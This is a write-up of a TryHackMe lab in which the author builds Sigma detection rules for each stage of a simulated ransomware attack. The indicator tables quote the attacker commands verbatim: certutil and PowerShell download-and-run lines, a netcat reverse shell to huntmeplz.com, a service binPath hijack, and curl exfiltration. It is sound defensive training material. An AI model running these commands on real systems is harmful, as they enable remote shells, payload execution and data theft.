# SigHunt Write-up

![Picture of the room](/Medium_rooms/SigHunt/Screenshots/00_Room.png)
> Link to the room: [SigHunt](https://tryhackme.com/room/sighunt)

Welcome to another defensive write-up from me. I've been trying to advance my defensive skills recently, so let's see what this room is about

We are playing the role of a detection engineer for our organization. Within our first week, the organization got hit by a ransomware attack. Thanks to the Incident response team, we get to know the details about this attack, so now it's our turn to create detection rules using Sigma language

## Attack Indicators

Before we continue, we need to get familiar with the attack chain. For that, we can look at the details the incident responders provided us. You can refer to these details in the **Task 2** section of this room. I'll be looking at each of them in detail during each rule we create

## Challenge 1: Malicious mshta

The attack started with a malicious HTA payload from a phishing link 

| Attack Technique | Indicators of Compromise                                                                                                                 |
| ---------------- | ---------------------------------------------------------------------------------------------------------------------------------------- |
| HTA payload      | Parent Image: chrome.exe<br><br>Image: mshta.exe<br><br>Command Line: C:\Windows\SysWOW64\mshta.exe C:\Users\victim\Downloads\update.hta |
> Details provided from Incident response Team

I will be showing my created rule and will explain the thought process behind it

![Picture of challenge1](/Medium_rooms/SigHunt/Screenshots/01_Challenge1.png)

Your first approach might've been to just check for a process creation which image ends with `\mshta.exe`. However, from the logs we know that the process gets spawned by `chrome.exe`, since we are trying to detect a phishing attack, so only the image is too broad. Looking at `logsource` of the Sigma rule, we know we are working with Sysmon. A process creation in sysmon generated `EventID 1`,

```yaml
logsource:
    product: windows
    service: sysmon
```
> The logsource block for this rule


## Challenge 2: Certutil Download

After the HTA Payload, Certutil tool gets executed to download the netcat binary 

| Attack Technique  | Indicators of Compromise                                                                                               |
| ----------------- | ---------------------------------------------------------------------------------------------------------------------- |
| Certutil Download | Image: certutil.exe<br><br>Command Line: certutil -urlcache -split -f hxxp{://}huntmeplz{.}com/ransom{.}exe ransom.exe |
> Please note: I defanged the URL 

Again, take a look at the raw log event and the provided details

![Picture of challenge2](/Medium_rooms/SigHunt/Screenshots/02_Challenge2.png)

We are checking for a process creation (`Sysmon EventID 1`) of `certutil.exe`. Only looking for that would be too broad, as IT staff might run this process for certificates. That's why we will be looking at the `CommandLine` for multiple indicators of the adversaries behavior. Flags like `-urlcache` or `-split` are usually suspicious, since they indicate a file download from a remote source. Also looking for their domain name and the binary they want to download will detect this behavior for sure  

## Challenge 3: Netcat Execution

Once the netcat binary got installed, the threat actor establishes a reverse shell

| Attack Technique     | Indicators of Compromise                                                                                                                                     |
| -------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Netcat Reverse Shell | Image: nc.exe<br><br>Command Line: C:\Users\victim\AppData\Local\Temp\nc.exe huntmeplz.com 4444 -e cmd.exe<br><br>MD5 Hash: 523613A7B9DFA398CBD5EBD2DD0F4F38 |

![Picture of challenge3](/Medium_rooms/SigHunt/Screenshots/03_Challenge3.png)

Again, establishing a reverse shell with netcat will spawn the `nc.exe` process. So we will be looking for process creation Event again with sysmon and also the image ending with `\nc.exe`. Since This event also generates a hash value, we can check for that specific hash as well. Just make sure to add the modifier `|contains` to it since that field stores more than just the MD5 hash. And of course, we will also check the `CommandLine` for indicators of that behavior with keywords like `huntmeplz[.]com`

## Challenge 4: PowerUp Enumeration

Once the netcat reverse shell is established, the threat actor will prepare for privilege escalation with the PowerShell script `PowerUp.ps1`

| Attack Technique    | Indicators of Compromise                                                                                                                                        |
| ------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| PowerUp Enumeration | Image: powershell.exe<br><br>Command Line: powershell "iex(new-object net.webclient).downloadstring('hxxp{://}huntmeplz{.}com/PowerUp.ps1'); Invoke-AllChecks;" |
> Please note: I defanged the URL

![Picture of challenge4](/Medium_rooms/SigHunt/Screenshots/04_Challenge4.png)

Before we continue, I feel kinda surprised why the room didn't let me add additional fields for additional context. I recommend adding these additional fields as well in a real life case, since the threat actor might try to avoid detection

```yaml
[...]
        ParentImage|endswith: '\cmd.exe'
        OriginalFileName: 'PowerShell.EXE'
```

Anyway, to explain what I did here. Like previously, I checked for sysmon Event ID 1, process creation and checked if the image ends with `\powershell.exe`. Then, to distinguish it from legitimate admin activity, I checked for keywords that are typical for suspicious LOLBins or transfer activity an attacker might use. And of course some indicators of the threat actor like `*huntmeplz.com*` or the script the attacker want's to use `*PowerUp.ps1*`

## Challenge 5: Service Binary Modification

Now the attacker will abuse service modification privileges to achieve System privileges

| Attack Technique            | Indicators of Compromise                                                                                                                      |
| --------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| Service Binary Modification | Image: sc.exe<br><br>Command Line: sc.exe config SNMPTRAP binPath= "C:\Users\victim\AppData\Local\Temp\rev.exe huntmeplz.com 4443 -e cmd.exe" |

![Picture of challenge5](/Medium_rooms/SigHunt/Screenshots/05_Challenge5.png)

You may notice that this time, I didn't check that much in the `CommandLine` field. That's because I realized we should only be focusing on indicators of the attack. However I do feel like that's not the best approach and we should add some more context to detect certain behavior. An attacker could just change his domain name and avoid our detection, as that's pretty low on the Pyramid of Pain.

The rule follows the same principal as my previous rules: Detect process creation of `sc.exe` and see if the CommandLine contains `huntmeplz.com`

## Challenge 6: RunOnce Persistence

With escalated privileges, the attacker tries to contain persistence

| Attack Technique    | Indicators of Compromise                                                                                                                                                          |
| ------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| RunOnce Persistence | Image: reg.exe<br><br>Command Line: reg add "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v MicrosoftUpdate /t REG_SZ /d "C:\Windows\System32\cmdd.exe" |

![Picture of challenge6](/Medium_rooms/SigHunt/Screenshots/06_Challenge6.png)

Same procedure as the other times: We check for the `reg.exe` to be created with the sysmon log source and check the CommandLine context for indicator of compromise, this time being `*cmdd.exe*` as this is the data the threat actor stores as an item in the registry. 

## Challenge 7: 7z Archive Collection

Once persistence is established, the threat actor wants to collect sensitive data by using 7-zip

| Attack Technique | Indicators of Compromise                               |
| ---------------- | ------------------------------------------------------ |
| 7-zip Collection | Image: 7z.exe<br><br>Command Line: 7z a exfil.zip * -p |

![Picture of challenge7](/Medium_rooms/SigHunt/Screenshots/07_Challenge7.png)

I think you slowly get it. We check if `7z.exe` got created and if the `CommandLine` contains `*exfil.zip*`, the rule will detect it.

Again, I feel like this rule isn't as great, a threat actor can just rename the zip and avoid the detection. A stateful detection, instead of an atomic one like this one, would be much better to detect such behavior, I feel like. More context would be needed to reliably detect such behavior

## Challenge 8: Curl Data Exfiltration

Once the data got collected, the adversary want's to exfiltrate the sensitive data, using **cURL** binary

| Attack Technique  | Indicators of Compromise                                                               |
| ----------------- | -------------------------------------------------------------------------------------- |
| cURL Exfiltration | Image: curl.exe<br><br>Command Line: curl -d @exfil.zip hxxp{://}huntmeplz{.}com:8080/ |
> Please Note: I defanged the URL

![Picture of challenge8](/Medium_rooms/SigHunt/Screenshots/08_Challenge8.png)

To make it quick, we check for `curl.exe` to be created, and check the context of the `CommandLine`. It will trigger if it finds the attackers domain `huntmeplz.com` in the field. As I mentioned before, the attacker will have no problem changing the domain name to avoid detection

## Challenge 9: Ransomware File Encryption

Coming to an end, the attacker will execute ransomware on the compromised host with a **huntme** file extension

| Attack Technique           | Indicators of Compromise                           |
| -------------------------- | -------------------------------------------------- |
| Ransomware File Encryption | Image: ransom.exe<br><br>Target Filename: *.huntme |
![Picture of challenge9](/Medium_rooms/SigHunt/Screenshots/09_Challenge9.png)

This time we had to change our approach slightly, as we don't detect whether `ransom.exe` got executed, but to see which file this process created. We can't undo the execution of `ransom.exe`, but we can see what it changed or created

For file creations, we use Sysmon `EventID 11`. The file that got created is logged in the field `TargetFilename` of the generated event. The `Image` field shows which process created the file. I would've added it to the sigma rule, but the room only wants `EventID` and `TargetFilename` as fields.
I modified `TargetFilename` with `|endswith` to detect the mentioned file extension IR told us about

## Conclusion

I honestly expected more from this room. I hoped I could use and learn different approaches for each detection rule, but in the end, I had to use the provided fields, and just did the same thing over and over again. It's nice to get the hang out of the sigma language, but I would've wished for more variation